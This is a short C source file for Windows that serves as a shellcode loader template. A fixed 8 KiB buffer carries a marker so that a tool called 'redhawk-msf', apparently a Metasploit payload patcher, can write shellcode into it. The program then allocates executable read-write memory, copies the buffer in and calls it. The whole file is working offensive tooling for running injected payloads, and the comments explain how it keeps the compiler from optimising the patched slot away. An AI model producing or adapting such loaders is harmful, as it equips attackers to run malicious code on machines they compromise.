#include <windows.h>

/* Shellcode slot patched by redhawk-msf: 8 KiB, marker at the first byte.
 * volatile stops GCC from folding the copy into a constant pool, which would
 * leave the patched slot unused at runtime. */
__attribute__((used, section(".rdata"))) static const volatile unsigned char sc[8192] = {
    'R', 'H', 'S', 'C', '0', '0', '0', '1',
    'M', 'A', 'R', 'K', 'E', 'R', '!', '!'
};

static void load_sc(void *m) {
    unsigned char *dst = (unsigned char *)m;
    for (unsigned i = 0; i < sizeof(sc); i++) dst[i] = sc[i];
}

int main(void) {
    void *m = VirtualAlloc(NULL, sizeof(sc), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m) return 1;
    load_sc(m);
    ((void (__stdcall *)(void))m)();
    return 0;
}
